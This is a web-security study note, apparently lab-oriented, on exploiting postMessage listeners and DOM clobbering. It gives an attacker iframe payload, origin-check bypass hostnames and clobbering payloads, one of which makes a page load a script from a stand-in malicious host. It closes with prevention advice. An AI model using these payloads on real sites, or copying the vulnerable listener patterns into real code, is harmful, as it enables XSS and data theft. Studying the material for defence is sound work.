# Web messages (postMessage) and DOM clobbering

## Web messages as a source (postMessage)
A page with `window.addEventListener('message', ...)` that uses `e.data` in a sink, without verifying
`e.origin`, lets an attacker page drive that sink from another origin.
Vulnerable listener:
```
window.addEventListener('message', function(e){ eval(e.data); });
```
Attacker page (no origin check, targetOrigin "*"):
```
<iframe src="//vulnerable-website" onload="this.contentWindow.postMessage('print()','*')">
```
Variants: a JSON message whose field reaches `innerHTML`/`location`; a `javascript:` URL into a
navigation sink.

### Origin-verification bypasses
- `e.origin.indexOf('normal-website.com') > -1` -> use origin `http://www.normal-website.com.evil.net`.
- `e.origin.startsWith(...)` / `endsWith('normal-website.com')` -> `http://www.evilnormal-website.com`.
- `null` origin -> send from a sandboxed iframe or a `data:` URL document.
Correct check: `e.origin === 'https://trusted'` (exact), plus message-shape validation.

### Impact
Cross-origin data theft (SOP breach), escalating to DOM XSS / account takeover depending on the sink.
Cross-ref `cors` (origin trust) and `websockets` (CSWSH is the same origin-trust failure on a handshake).

## DOM clobbering
When XSS is blocked but you can inject HTML whose `id`/`name` attributes survive the sanitizer, overwrite
("clobber") a JS global or object property with a DOM node/collection.

- Overwrite a config global used to build a script URL:
  ```
  // vulnerable: let o = window.someObject || {}; script.src = o.url;
  <a id=someObject><a id=someObject name=url href=//malicious-website.com/evil.js>
  ```
  Two anchors with the same `id` form a collection that clobbers `someObject`; `name=url` clobbers
  `someObject.url` -> the app loads the attacker's script. (PortSwigger EXPERT lab.)
- Bypass an attribute-blacklist HTML filter by clobbering `attributes`:
  ```
  <form onclick=alert(1)><input id=attributes>Click me
  ```
  The filter loops `form.attributes` (now the clobbered `<input>`, undefined length), removes nothing,
  and `onclick` survives. (PortSwigger EXPERT lab.)
- Clobber `document` properties: `<img name=cookie>`, `<img name=body>`, `<form name=document><img
  name=cookie></form>`, `<iframe name=location srcdoc=...>`.

### Prevention
Verify objects are what you expect (e.g. `attributes instanceof NamedNodeMap`); avoid `global || {}`;
use DOMPurify (clobbering-aware).
